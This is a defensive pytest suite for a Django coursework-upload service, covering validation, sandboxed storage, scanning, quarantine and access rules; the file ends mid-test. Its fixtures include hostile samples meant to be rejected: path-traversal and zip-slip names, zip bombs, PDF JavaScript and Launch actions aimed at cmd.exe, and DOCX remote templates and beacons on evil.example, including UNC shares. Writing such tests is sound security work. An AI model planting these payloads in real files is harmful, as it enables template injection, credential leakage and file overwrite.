"""Coursework file uploads (WP2, D34): validation, sandboxed storage, rules, scan and quarantine, access."""

import datetime
import io
import os
import stat
import zipfile
import zlib
from decimal import Decimal

import pytest
from django.core.cache import cache
from django.core.files.uploadedfile import SimpleUploadedFile
from django.db import connection
from django.utils import timezone

from apps.academics.models import Enrolment, OfferingStatus
from apps.assessment.models import AssessmentType, Assignment, Grade, ScanStatus, SubmissionFile
from apps.assessment.services import uploads
from apps.assessment.services.av import ScannerUnavailable
from apps.assessment.tasks import enqueue_pending_scans, scan_submission_file
from apps.assessment.tests.conftest import EICAR_MARKER, FakeScanner
from apps.audit.models import AuditLog
from apps.rbac.models import ScopeType
from apps.rbac.services import grant_role

pytestmark = pytest.mark.django_db
BASE = "/api/v1/assessment/"
PDF = "application/pdf"
DOCX = uploads.CANONICAL_TYPE["docx"]
ZIP = "application/zip"


# --------------------------------------------------------------------------- builders
def pdf_bytes(extra: bytes = b"") -> bytes:
    return b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n" + extra + b"\ntrailer\n<< >>\n%%EOF\n"


def zip_bytes(entries: dict[str, bytes], *, compression=zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression) as zf:
        for name, data in entries.items():
            zf.writestr(name, data)
    return buf.getvalue()


def docx_bytes(extra: dict[str, bytes] | None = None, content_types: bytes = b"<Types/>") -> bytes:
    return zip_bytes({"[Content_Types].xml": content_types, "word/document.xml": b"<w:document/>", **(extra or {})})


def make_file(name="essay.pdf", content=None, content_type=PDF) -> SimpleUploadedFile:
    return SimpleUploadedFile(name, pdf_bytes() if content is None else content, content_type)


def post_file(client, assignment, upload=None, **extra):
    return client.post(f"{BASE}assignments/{assignment.pk}/files/", {"file": upload or make_file(), **extra},
                       format="multipart")


def backdate(delta: datetime.timedelta, **filters) -> None:
    """Move received_at into the past. On Postgres the immutability trigger forbids it, so triggers are switched off
    for this one statement (the test database user is a superuser)."""
    when = timezone.now() - delta
    if connection.vendor == "postgresql":
        with connection.cursor() as cursor:
            cursor.execute("SET session_replication_role = replica")
    try:
        SubmissionFile.objects.filter(**filters).update(received_at=when)
    finally:
        if connection.vendor == "postgresql":
            with connection.cursor() as cursor:
                cursor.execute("SET session_replication_role = DEFAULT")


def files_on_disk(root):
    return [p for p in root.rglob("*") if p.is_file()]


# --------------------------------------------------------------------------- fixtures
@pytest.fixture
def assignment(world):
    return Assignment.objects.create(offering=world.offering_cs, title="Essay 1", instructions="Write.",
                                     due_at=timezone.now() + datetime.timedelta(days=3), max_score=Decimal("50"))


@pytest.fixture
def late_assignment(world):
    return Assignment.objects.create(offering=world.offering_cs, title="Late", instructions="Write.",
                                     due_at=timezone.now() - datetime.timedelta(days=1), max_score=Decimal("50"))


@pytest.fixture
def uploaded(world, assignment, client_for):
    """A PENDING file owned by world.student."""
    r = post_file(client_for(world.student), assignment)
    assert r.status_code == 201, r.content
    return SubmissionFile.objects.get(pk=r.json()["id"])


def scan(row):
    return scan_submission_file(str(row.pk), str(row.student_id))


# --------------------------------------------------------------------------- happy path
@pytest.mark.parametrize("name, content, ctype, ext", [
    ("essay.pdf", None, PDF, "pdf"),
    ("report.docx", docx_bytes(), DOCX, "docx"),
    ("project.zip", zip_bytes({"a.txt": b"hello"}), ZIP, "zip"),
    ("project2.ZIP", zip_bytes({"a.txt": b"hello"}), "application/x-zip-compressed", "zip"),
])
def test_valid_upload_gives_receipt_and_stores_sandboxed(world, assignment, client_for, upload_env, name, content,
                                                         ctype, ext):
    import hashlib

    data = pdf_bytes() if content is None else content
    before = timezone.now()
    r = post_file(client_for(world.student), assignment, make_file(name, data, ctype))
    assert r.status_code == 201, r.content
    body = r.json()
    row = SubmissionFile.objects.get(pk=body["id"])
    assert body["sha256"] == hashlib.sha256(data).hexdigest() == row.sha256
    assert body["size_bytes"] == len(data) and body["extension"] == ext
    assert body["scan_status"] == "PENDING" and body["is_late"] is False
    assert body["original_filename"] == name and body["assignment_id"] == str(assignment.pk)
    assert row.received_at >= before  # server clock
    assert body["receipt"].startswith(f"SecureLearn receipt {row.pk}: SHA-256 {row.sha256} received ")
    assert body["receipt"].endswith(" UTC") and body["received_at"].endswith("Z")
    assert set(body) == {"id", "assignment_id", "original_filename", "extension", "size_bytes", "sha256",
                         "received_at", "is_late", "scan_status", "receipt"}
    stored = upload_env / "files" / str(row.storage_name)
    assert stored.read_bytes() == data
    assert stored.suffix == ""
    if os.name != "nt":
        assert stat.S_IMODE(stored.stat().st_mode) == 0o600
    assert all(name.lower() not in p.name.lower() for p in files_on_disk(upload_env))
    assert not list((upload_env / "tmp").iterdir())
    assert AuditLog.objects.filter(action="submission_file.upload", object_id=str(row.pk)).exists()


def test_client_name_never_reaches_the_path_or_headers(world, assignment, client_for, upload_env):
    r = post_file(client_for(world.student), assignment, make_file("..\\..\\evil/../../x.pdf"))
    assert r.status_code == 201, r.content
    assert r.json()["original_filename"] == "x.pdf"
    row = SubmissionFile.objects.get()
    assert [p.name for p in files_on_disk(upload_env)] == [str(row.storage_name)]


def test_filename_cleaning():
    assert uploads.clean_filename("a/b\\c  d\t.pdf") == "c d.pdf"
    assert uploads.clean_filename("e\u0301.pdf") == "\u00e9.pdf"  # NFC
    assert len(uploads.clean_filename("a" * 400 + ".pdf")) == 404  # cut to 255 only when stored
    for bad in ("", "\0.pdf", "   ", "dir/"):
        with pytest.raises(Exception):
            uploads.clean_filename(bad)


# --------------------------------------------------------------------------- rejected uploads
def pdf_with_stream(payload: bytes, dictionary: bytes = b"<< /Type /ObjStm /N 1 /First 0 /Filter /FlateDecode >>") -> bytes:
    """A PDF with one Flate stream (by default an object stream, where action dictionaries can hide)."""
    body = zlib.compress(payload)
    return pdf_bytes(b"5 0 obj\n" + dictionary + b"\nstream\n" + body + b"\nendstream\nendobj")


def _flate_obj(num: int, dictionary: bytes, payload: bytes) -> bytes:
    body = zlib.compress(payload, 9)
    return (b"%d 0 obj\n<< %s /Length %d /Filter /FlateDecode >>\nstream\n" % (num, dictionary, len(body))
            + body + b"\nendstream\nendobj\n")


def latex_like_pdf(catalog_extra: bytes = b"") -> bytes:
    """Reproducible stand-in for a pdfLaTeX + hyperref thesis (no TeX toolchain needed in CI), with the parts that
    matter to the validator laid out the way pdfTeX 1.40 writes them with object streams:
    * the catalog and link annotations packed in a Flate /ObjStm, with hyperref's default "/OpenAction [3 0 R /Fit]",
      /URI and /GoTo link actions;
    * a Flate page content stream and a Flate raster image that inflates to 24 MiB at about 1000:1 (a scanned page or
      a large plot: ordinary, and not an object stream);
    * a cross-reference stream and %%EOF."""
    objstm = (b"1 0 2 120 6 260 7 380 "
              b"<< /Type /Catalog /Pages 2 0 R /Outlines 8 0 R /OpenAction [3 0 R /Fit] /PageMode /UseOutlines "
              + catalog_extra + b" >> "
              b"<< /Type /Pages /Kids [3 0 R] /Count 1 >> "
              b"<< /Type /Annot /Subtype /Link /Border [0 0 1] /H /I /C [0 1 1] /Rect [71 600 200 612] "
              b"/A << /S /URI /URI (https://example.org/paper) >> >> "
              b"<< /Type /Annot /Subtype /Link /Border [0 0 1] /H /I /C [1 0 0] /Rect [71 580 90 592] "
              b"/A << /S /GoTo /D (section.1) >> >> "
              b"<< /Producer (pdfTeX-1.40.26) /Creator (LaTeX with hyperref) >>")
    content = b"BT /F8 9.9626 Tf 148.712 707.125 Td [(Coursework)-333(report)]TJ ET q 400 0 0 200 100 300 cm /Im1 Do Q"
    return (b"%PDF-1.5\n%\xd0\xd4\xc5\xd8\n"
            + _flate_obj(4, b"", content)
            + _flate_obj(5, b"/Type /XObject /Subtype /Image /Width 4096 /Height 2048 /ColorSpace /DeviceRGB "
                            b"/BitsPerComponent 8", b"\xff" * (24 * 1024 * 1024))
            + _flate_obj(9, b"/Type /ObjStm /N 5 /First 22", objstm)
            + _flate_obj(10, b"/Type /XRef /Index [0 11] /W [1 3 1] /Root 1 0 R /Info 7 0 R /Size 11",
                         b"\x00" * 55)
            + b"startxref\n9\n%%EOF\n")


def word_chart_docx(*, settings_rels: str | None = None) -> bytes:
    """Reproducible stand-in for a Word 365 report with a native chart, laid out as Word writes it: the chart's data
    workbook in word/embeddings/*.xlsx (package relationship), an external hyperlink (with an apostrophe in the URL),
    and the template it was created from recorded as an external file:/// attachedTemplate."""
    rel_ns = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
    xlsx = zip_bytes({"[Content_Types].xml": b"<Types/>", "xl/workbook.xml": b"<workbook/>",
                      "xl/worksheets/sheet1.xml": b"<worksheet><sheetData/></worksheet>"})
    if settings_rels is None:
        settings_rels = (f'<Relationship Id="rId1" Type="{rel_ns}/attachedTemplate" '
                         'Target="file:///C:\\Users\\student\\AppData\\Roaming\\Microsoft\\Templates\\'
                         'Coursework%20Template.dotx" TargetMode="External"/>')

    def rels(body: str) -> bytes:
        return ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\r\n<Relationships '
                'xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' + body + "</Relationships>"
                ).encode()

    return zip_bytes({
        "[Content_Types].xml": (
            b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\r\n<Types xmlns="http://schemas.openxmlformats.org'
            b'/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package'
            b'.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="xlsx" '
            b'ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"/><Override PartName="/word'
            b'/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"'
            b'/><Override PartName="/word/charts/chart1.xml" ContentType="application/vnd.openxmlformats-officedocument.'
            b'drawingml.chart+xml"/><Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-'
            b'officedocument.wordprocessingml.settings+xml"/></Types>'),
        "_rels/.rels": rels(f'<Relationship Id="rId1" Type="{rel_ns}/officeDocument" Target="word/document.xml"/>'),
        "word/document.xml": (b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>'
                              b'<w:p><w:r><w:drawing><c:chart r:id="rId5"/></w:drawing></w:r></w:p></w:body></w:document>'),
        "word/_rels/document.xml.rels": rels(
            f'<Relationship Id="rId3" Type="{rel_ns}/settings" Target="settings.xml"/>'
            f'<Relationship Id="rId5" Type="{rel_ns}/chart" Target="charts/chart1.xml"/>'
            f"<Relationship Id='rId6' Type='{rel_ns}/hyperlink' Target=\"https://example.org/it's-cited\" "
            "TargetMode='External'/>"),
        "word/settings.xml": b'<w:settings><w:attachedTemplate r:id="rId1"/></w:settings>',
        "word/_rels/settings.xml.rels": rels(settings_rels),
        "word/charts/chart1.xml": b'<c:chartSpace><c:externalData r:id="rId1"/></c:chartSpace>',
        "word/charts/_rels/chart1.xml.rels": rels(
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/package" '
            'Target="../embeddings/Microsoft_Excel_Worksheet.xlsx"/>'),
        "word/embeddings/Microsoft_Excel_Worksheet.xlsx": xlsx,
    })


def duplicate_part_docx() -> bytes:
    import warnings

    buf = io.BytesIO()
    with warnings.catch_warnings(), zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        warnings.simplefilter("ignore")  # zipfile warns about the duplicate name, which is the point
        zf.writestr("[Content_Types].xml", b"<Types/>")
        zf.writestr("word/document.xml", b"<w:document/>")
        zf.writestr("[Content_Types].xml", b"<Types>macroEnabled</Types>")
    return buf.getvalue()


def _external(rel_type: str, target: str) -> str:
    return (f'<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{rel_type}" '
            f'Target="{target}" TargetMode="External"/>')


def docx_with_rel(rel: str) -> bytes:
    rels = ('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            + rel + "</Relationships>").encode()
    return docx_bytes({"word/_rels/document.xml.rels": rels})


def lying_count_zip() -> bytes:
    """A small valid zip whose end-of-central-directory record claims 5000 entries."""
    import struct

    data = bytearray(zip_bytes({"a.txt": b"x"}))
    pos = data.rfind(b"PK\x05\x06")
    struct.pack_into("<HH", data, pos + 8, 5000, 5000)
    return bytes(data)


BOMB = zip_bytes({"zeros.bin": b"\0" * 5_000_000})
MANY = zip_bytes({f"f{i}.txt": b"x" for i in range(1001)}, compression=zipfile.ZIP_STORED)


def encrypted_zip() -> bytes:
    data = bytearray(zip_bytes({"secret.txt": b"hello"}))
    for marker in (b"PK\x03\x04", b"PK\x01\x02"):  # set general purpose flag bit 0 in local and central headers
        i = data.find(marker)
        offset = 6 if marker == b"PK\x03\x04" else 8
        data[i + offset] |= 0x1
    return bytes(data)


@pytest.mark.parametrize("label, upload", [
    ("exe", lambda: make_file("evil.exe", b"MZ\x90\x00", "application/octet-stream")),
    ("no extension", lambda: make_file("evil", pdf_bytes())),
    ("pdf holding a zip", lambda: make_file("x.pdf", zip_bytes({"a": b"b"}), PDF)),
    ("docx declared as pdf", lambda: make_file("x.docx", docx_bytes(), PDF)),
    ("pdf declared as zip", lambda: make_file("x.pdf", pdf_bytes(), ZIP)),
    ("docx with vbaProject.bin", lambda: make_file("x.docx", docx_bytes({"word/vbaProject.bin": b"x"}), DOCX)),
    ("docx macro content type", lambda: make_file(
        "x.docx", docx_bytes(content_types=b"<Types>application/vnd.ms-word.document.macroEnabled.main+xml</Types>"),
        DOCX)),
    ("docx without document.xml", lambda: make_file("x.docx", zip_bytes({"[Content_Types].xml": b"<T/>"}), DOCX)),
    ("pdf /JavaScript", lambda: make_file("x.pdf", pdf_bytes(b"<< /S /JavaScript /JS (app.alert(1)) >>"))),
    ("pdf /Launch", lambda: make_file("x.pdf", pdf_bytes(b"<< /S /Launch >>"))),
    ("pdf /EmbeddedFile", lambda: make_file("x.pdf", pdf_bytes(b"<< /Type /EmbeddedFile >>"))),
    ("pdf /XFA", lambda: make_file("x.pdf", pdf_bytes(b"<< /XFA [] >>"))),
    ("pdf without eof", lambda: make_file("x.pdf", b"%PDF-1.4\nno trailer here")),
    ("encrypted zip", lambda: make_file("x.zip", encrypted_zip(), ZIP)),
    ("zip bomb", lambda: make_file("x.zip", BOMB, ZIP)),
    ("1001 entries", lambda: make_file("x.zip", MANY, ZIP)),
    ("garbage zip", lambda: make_file("x.zip", b"PK\x03\x04garbage", ZIP)),
    ("empty file", lambda: make_file("x.pdf", b"", PDF)),
    ("pdf hex-escaped /J#61vaScript", lambda: make_file("x.pdf", pdf_bytes(b"<< /S /J#61vaScript >>"))),
    ("pdf hex-escaped /#4Aava#53cript", lambda: make_file("x.pdf", pdf_bytes(b"<< /S /#4Aava#53cript >>"))),
    ("pdf /AA", lambda: make_file("x.pdf", pdf_bytes(b"<< /AA << /O 5 0 R >> >>"))),
    ("pdf /RichMedia", lambda: make_file("x.pdf", pdf_bytes(b"<< /Subtype /RichMedia >>"))),
    ("pdf /SubmitForm", lambda: make_file("x.pdf", pdf_bytes(b"<< /S /SubmitForm >>"))),
    ("pdf /ImportData", lambda: make_file("x.pdf", pdf_bytes(b"<< /S /ImportData >>"))),
    ("pdf /GoToE", lambda: make_file("x.pdf", pdf_bytes(b"<< /S /GoToE >>"))),
    ("pdf /Encrypt", lambda: make_file("x.pdf", pdf_bytes(b"<< /Encrypt 9 0 R >>"))),
    ("pdf javascript hidden in an object stream", lambda: make_file(
        "x.pdf", pdf_with_stream(b"<< /S /JavaScript /JS (x) >>"))),
    ("pdf escaped javascript in an object stream", lambda: make_file(
        "x.pdf", pdf_with_stream(b"<< /S /J#61vaScript >>"))),
    ("pdf object stream with an escaped /Obj#53tm type", lambda: make_file("x.pdf", pdf_with_stream(
        b"<< /OpenAction << /S /JavaScript /JS (x) >> >>", b"<< /Type /Obj#53tm /N 1 /First 0 /Filter /FlateDecode >>"))),
    ("pdf object stream whose dictionary is padded past 64 KiB", lambda: make_file("x.pdf", pdf_bytes(
        b"5 0 obj\n<< /Type /ObjStm /Pad (" + b"A" * 70_000 + b") /Filter /FlateDecode >>\nstream\n"
        + zlib.compress(b"<< /S /Launch /F (cmd.exe) >>") + b"\nendstream\nendobj"))),
    ("pdf document-level javascript in a LaTeX-like file", lambda: make_file(
        "x.pdf", latex_like_pdf(b"/Names << /JavaScript 20 0 R >>"))),
    ("pdf object stream bomb", lambda: make_file("x.pdf", pdf_with_stream(b"\0" * (30 * 1024 * 1024)))),
    ("docx upper-case VBAProject.BIN", lambda: make_file("x.docx", docx_bytes({"Word/VBAProject.BIN": b"x"}), DOCX)),
    ("docx upper-case MACROENABLED", lambda: make_file(
        "x.docx", docx_bytes(content_types=b"<Types>APPLICATION/VND.MS-WORD.DOCUMENT.MACROENABLED.MAIN+XML</Types>"), DOCX)),
    ("docx macro marker after 64 KiB", lambda: make_file(
        "x.docx", docx_bytes(content_types=b"<Types>" + b" " * 100_000 + b"macroEnabled</Types>"), DOCX)),
    ("docx attachedTemplate", lambda: make_file("x.docx", docx_with_rel(
        '<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
        'Target="https://evil.example/t.dotm" TargetMode="External"/>'), DOCX)),
    ("docx oleObject", lambda: make_file("x.docx", docx_with_rel(
        '<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" '
        'Target="embeddings/o.bin"/>'), DOCX)),
    ("docx activeX", lambda: make_file("x.docx", docx_with_rel(
        "<Relationship Id='r1' Type='http://schemas.microsoft.com/office/2006/relationships/activeXControl' "
        "Target='activeX/activeX1.xml'/>"), DOCX)),
    ("docx external image", lambda: make_file("x.docx", docx_with_rel(
        '<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" '
        'Target="https://evil.example/beacon.png" TargetMode="External"/>'), DOCX)),
    ("docx OLE object in word/embeddings", lambda: make_file(
        "x.docx", docx_bytes({"word/embeddings/oleObject1.bin": b"\xd0\xcf\x11\xe0"}), DOCX)),
    ("docx macro workbook in word/embeddings", lambda: make_file(
        "x.docx", docx_bytes({"word/embeddings/Microsoft_Excel_Macro-Enabled_Worksheet.xlsm": b"PK"}), DOCX)),
    ("docx remote frame with hyperlink text in its target", lambda: make_file("x.docx", docx_with_rel(
        _external("frame", "https://evil.example/relationships/hyperlink")), DOCX)),
    ("docx template on a file://host share", lambda: make_file("x.docx", docx_with_rel(
        _external("attachedTemplate", "file://evil.example/share/t.dotm")), DOCX)),
    ("docx template on a UNC path", lambda: make_file("x.docx", docx_with_rel(
        _external("attachedTemplate", "\\\\evil.example\\share\\t.dotm")), DOCX)),
    ("docx template on file:/// UNC", lambda: make_file("x.docx", docx_with_rel(
        _external("attachedTemplate", "file:///\\\\evil.example\\share\\t.dotm")), DOCX)),
    ("docx Word chart with a remote template", lambda: make_file("x.docx", word_chart_docx(
        settings_rels=_external("attachedTemplate", "https://evil.example/t.dotm")), DOCX)),
    ("docx rels padded past 1 MiB", lambda: make_file("x.docx", docx_with_rel(
        "<!--" + os.urandom(600_000).hex() + "-->" + _external("attachedTemplate", "https://evil.example/t.dotm")),
        DOCX)),
    ("docx content types past 1 MiB", lambda: make_file("x.docx", docx_bytes(
        content_types=b"<Types><!--" + os.urandom(600_000).hex().encode() + b"-->macroEnabled</Types>"), DOCX)),
    ("docx duplicate part names", lambda: make_file("x.docx", duplicate_part_docx(), DOCX)),
    ("zip entry ../", lambda: make_file("x.zip", zip_bytes({"../evil.txt": b"x"}), ZIP)),
    ("zip entry inside ..", lambda: make_file("x.zip", zip_bytes({"a/../b.txt": b"x"}), ZIP)),
    ("zip absolute entry", lambda: make_file("x.zip", zip_bytes({"/abs.txt": b"x"}), ZIP)),
    ("zip drive letter entry", lambda: make_file("x.zip", zip_bytes({"C:/win.txt": b"x"}), ZIP)),
    ("zip backslash entry", lambda: make_file("x.zip", zip_bytes({"aXb.txt": b"x"}).replace(b"aXb.txt", b"a\\b.txt"), ZIP)),
    ("zip lying entry count", lambda: make_file("x.zip", lying_count_zip(), ZIP)),
    ("one byte over 10 MiB", lambda: make_file("x.pdf", pdf_bytes(b"A" * (10 * 1024 * 1024)), PDF)),
])
def test_rejected_uploads_leave_nothing_behind(world, assignment, client_for, upload_env, label, upload):
    if label == "zip backslash entry" and os.name == "nt":
        pytest.skip("zipfile turns a backslash into a slash on Windows; the check runs on Linux and in Docker")
    r = post_file(client_for(world.student), assignment, upload())
    assert r.status_code in (400, 413), (label, r.status_code, r.content)
    if r.status_code == 400:
        assert "file" in r.json()["error"]["fields"]
    assert not SubmissionFile.objects.exists()
    assert files_on_disk(upload_env) == []


def test_pdf_just_under_the_cap_is_accepted(world, assignment, client_for, settings):
    settings.SUBMISSION_UPLOAD_MAX_BYTES = 4096
    ok = pdf_bytes(b"A" * 3000)
    assert post_file(client_for(world.student), assignment, make_file("ok.pdf", ok)).status_code == 201
    too_big = pdf_bytes(b"A" * 5000)
    r = post_file(client_for(world.student), assignment, make_file("big.pdf", too_big))
    assert r.status_code == 400 and r.json()["error"]["fields"]["file"] == [uploads.R_SIZE]


def test_extra_multipart_field_and_two_files_are_rejected(world, assignment, client_for, upload_env):
    client = client_for(world.student)
    r = post_file(client, assignment, note="hi")
    assert r.status_code == 400 and r.json()["error"]["fields"] == {"note": ["Unknown field."]}
    r = client.post(f"{BASE}assignments/{assignment.pk}/files/",
                    {"file": [make_file("a.pdf"), make_file("b.pdf")]}, format="multipart")
    assert r.status_code == 400
    r = client.post(f"{BASE}assignments/{assignment.pk}/files/", {"other": make_file("a.pdf")}, format="multipart")
    assert r.status_code == 400
    r = client.post(f"{BASE}assignments/{assignment.pk}/files/", {}, format="multipart")
    assert r.status_code == 400
    assert not SubmissionFile.objects.exists() and files_on_disk(upload_env) == []


def test_json_body_is_refused(world, assignment, client_for):
    r = client_for(world.student).post(f"{BASE}assignments/{assignment.pk}/files/", {"file": "x"}, format="json")
    assert r.status_code == 415


def test_benign_pdf_names_and_docx_hyperlinks_are_accepted(world, assignment, client_for):
    client = client_for(world.student)
    ok_pdf = pdf_bytes(b"<< /Author (Ada) /AAPL true /JSON 1 /Type /Annot >>")
    assert post_file(client, assignment, make_file("ok.pdf", ok_pdf)).status_code == 201
    link = ('<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" '
            'Target="https://example.org/" TargetMode="External"/>')
    assert post_file(client, assignment, make_file("ok.docx", docx_with_rel(link), DOCX)).status_code == 201
    assert post_file(client, assignment, make_file("ok.zip", zip_bytes({"dir/a.txt": b"x"}), ZIP)).status_code == 201


@pytest.mark.parametrize("label, upload", [
    ("LaTeX/hyperref PDF: OpenAction /Fit, URI and GoTo links, 24 MiB raster", lambda: make_file(
        "thesis.pdf", latex_like_pdf())),
    ("LibreOffice catalog OpenAction", lambda: make_file(
        "report.pdf", pdf_bytes(b"<< /Type /Catalog /Pages 2 0 R /OpenAction [1 0 R /XYZ null null 0] /Lang (en-GB) >>"))),
    ("large non-object Flate stream (scanned page)", lambda: make_file("scan.pdf", pdf_with_stream(
        b"\0" * (30 * 1024 * 1024), b"<< /Type /XObject /Subtype /Image /Width 8192 /Height 1280 /Filter /FlateDecode >>"))),
    ("Word chart DOCX: embedded .xlsx, hyperlink, local file:/// template", lambda: make_file(
        "report.docx", word_chart_docx(), DOCX)),
])
def test_ordinary_coursework_documents_are_accepted(world, assignment, client_for, label, upload):
    """False-positive guard: what LaTeX, LibreOffice and Word produce by default must upload."""
    r = post_file(client_for(world.student), assignment, upload())
    assert r.status_code == 201, (label, r.content)


def test_rejection_reasons_for_external_content_and_macros(world, assignment, client_for):
    client = client_for(world.student)
    remote = word_chart_docx(settings_rels=_external("attachedTemplate", "https://evil.example/t.dotm"))
    r = post_file(client, assignment, make_file("x.docx", remote, DOCX))
    assert r.json()["error"]["fields"]["file"] == [uploads.R_EXTERNAL]
    ole = docx_bytes({"word/embeddings/oleObject1.bin": b"x"})
    r = post_file(client, assignment, make_file("y.docx", ole, DOCX))
    assert r.json()["error"]["fields"]["file"] == [uploads.R_MACRO]


def test_zip_directory_is_checked_before_zipfile_parses_it(world, assignment, client_for, monkeypatch):
    def forbidden(*args, **kwargs):
        raise AssertionError("zipfile.ZipFile must not be reached")

    monkeypatch.setattr(uploads.zipfile, "ZipFile", forbidden)
    r = post_file(client_for(world.student), assignment, make_file("x.zip", MANY, ZIP))
    assert r.status_code == 400 and r.json()["error"]["fields"]["file"] == [uploads.R_ARCHIVE]


def test_zip_with_x_exe_pdf_name_is_checked_as_pdf(world, assignment, client_for):
    r = post_file(client_for(world.student), assignment, make_file("x.exe.pdf", zip_bytes({"a": b"b"}), PDF))
    assert r.status_code == 400 and r.json()["error"]["fields"]["file"] == [uploads.R_CONTENT]


# --------------------------------------------------------------------------- rules
def test_not_enrolled_is_refused(world, assignment, client_for):
    # student_other studies MATH only
    r = post_file(client_for(world.student_other), assignment)
    assert r.status_code in (403, 404)
    assert not SubmissionFile.objects.exists()


def test_staff_cannot_upload(world, assignment, client_for):
    assert post_file(client_for(world.instructor_cs), assignment).status_code == 403


def test_closed_offering_is_409(world, assignment, client_for):
    world.offering_cs.status = OfferingStatus.CLOSED
    world.offering_cs.save()
    r = post_file(client_for(world.student), assignment)
    assert r.status_code in (404, 409)  # a closed offering may also drop out of the enrolled view
    assert not SubmissionFile.objects.exists()


def test_graded_assignment_is_locked(world, assignment, client_for):
    enrol = Enrolment.objects.get(user=world.student, offering=world.offering_cs)
    Grade.objects.create(enrolment=enrol, assessment_type=AssessmentType.ASSIGNMENT, assessment_id=assignment.pk,
                         score=Decimal("10"), graded_by=world.instructor_cs)
    r = post_file(client_for(world.student), assignment)
    assert r.status_code == 409
    assert not SubmissionFile.objects.exists()


def test_sixth_upload_is_409(world, assignment, client_for):
    client = client_for(world.student)
    for _ in range(5):
        assert post_file(client, assignment).status_code == 201
    r = post_file(client, assignment)
    assert r.status_code == 409
    assert SubmissionFile.objects.count() == 5


def test_first_late_upload_is_allowed_and_flagged_second_is_409(world, late_assignment, client_for):
    client = client_for(world.student)
    first = post_file(client, late_assignment)
    assert first.status_code == 201 and first.json()["is_late"] is True
    assert post_file(client, late_assignment).status_code == 409
    assert SubmissionFile.objects.count() == 1


def test_row_creation_failure_unlinks_the_stored_file(world, assignment, client_for, upload_env, monkeypatch):
    def boom(*args, **kwargs):
        raise RuntimeError("db down")

    monkeypatch.setattr(SubmissionFile.objects, "create", boom)
    client = client_for(world.student)
    client.raise_request_exception = False
    r = post_file(client, assignment)
    assert r.status_code == 500
    assert files_on_disk(upload_env) == []


# --------------------------------------------------------------------------- scan, download, quarantine
def test_clean_scan_then_download(world, uploaded, client_for, upload_env):
    assert client_for(world.student).get(f"{BASE}submission-files/{uploaded.pk}/download/").status_code == 409
    assert scan(uploaded) == "CLEAN"
    uploaded.refresh_from_db()
    assert uploaded.scan_status == ScanStatus.CLEAN and uploaded.scanned_at and uploaded.scan_attempts == 1
    # the second half of the verdict: the worker moved the file from files/ to clean/
    assert not (upload_env / "files" / str(uploaded.storage_name)).exists()
    assert (upload_env / "clean" / str(uploaded.storage_name)).read_bytes() == pdf_bytes()
    r = client_for(world.student).get(f"{BASE}submission-files/{uploaded.pk}/download/")
    assert r.status_code == 200
    assert r["Content-Disposition"] == f'attachment; filename="submission-{uploaded.pk}.pdf"'
    assert r["Content-Type"] == "application/pdf"
    assert r["X-Content-Type-Options"] == "nosniff"
    assert "sandbox" in r["Content-Security-Policy"] and "default-src 'none'" in r["Content-Security-Policy"]
    assert r["Cross-Origin-Resource-Policy"] == "same-origin"
    assert r["Cache-Control"] == "no-store"
    assert b"".join(r.streaming_content) == pdf_bytes()
    assert "essay" not in r["Content-Disposition"]
    assert AuditLog.objects.filter(action="submission_file.scan_clean", actor_role="SERVICE:scanner").exists()
    assert AuditLog.objects.filter(action="submission_file.download", outcome="SUCCESS").exists()
    # the instructor can download a CLEAN file too
    assert client_for(world.instructor_cs).get(f"{BASE}submission-files/{uploaded.pk}/download/").status_code == 200


def test_infected_file_is_quarantined_and_never_served(world, assignment, client_for, upload_env, caplog):
    client = client_for(world.student)
    r = post_file(client, assignment, make_file("bad.pdf", pdf_bytes(b"% " + EICAR_MARKER)))
    row = SubmissionFile.objects.get(pk=r.json()["id"])
    with caplog.at_level("WARNING", logger="securelearn.security"):
        assert scan(row) == "INFECTED"
    row.refresh_from_db()
    assert row.scan_status == ScanStatus.INFECTED and row.scan_signature == "Win.Test.EICAR_HDB-1"
    assert not (upload_env / "files" / str(row.storage_name)).exists()
    quarantined = upload_env / "quarantine" / str(row.storage_name)
    assert quarantined.exists()
    if os.name != "nt":
        assert stat.S_IMODE(quarantined.stat().st_mode) == 0o400
    assert client.get(f"{BASE}submission-files/{row.pk}/download/").status_code == 409
    assert client_for(world.instructor_cs).get(f"{BASE}submission-files/{row.pk}/download/").status_code == 409
    assert AuditLog.objects.filter(action="submission_file.quarantine", outcome="DENIED",
                                   actor_role="SERVICE:scanner").exists()
    assert any(getattr(rec, "event", "") == "upload.malware" and rec.file_id == str(row.pk) for rec in caplog.records)
    assert "bad.pdf" not in caplog.text


def test_clean_status_set_outside_the_scanner_is_never_served(world, uploaded, client_for, upload_env, caplog):
    """Two-factor CLEAN: an UPDATE of scan_status (SQL injection as the owner, whom RLS lets update the row) does not
    move the file into clean/, so the download refuses it, audits a denial and raises a security event."""
    SubmissionFile.objects.filter(pk=uploaded.pk).update(scan_status=ScanStatus.CLEAN)  # a bare UPDATE, no file move
    uploaded.refresh_from_db()
    assert uploaded.scan_status == ScanStatus.CLEAN
    with caplog.at_level("ERROR", logger="securelearn.security"):
        for user in (world.student, world.instructor_cs):
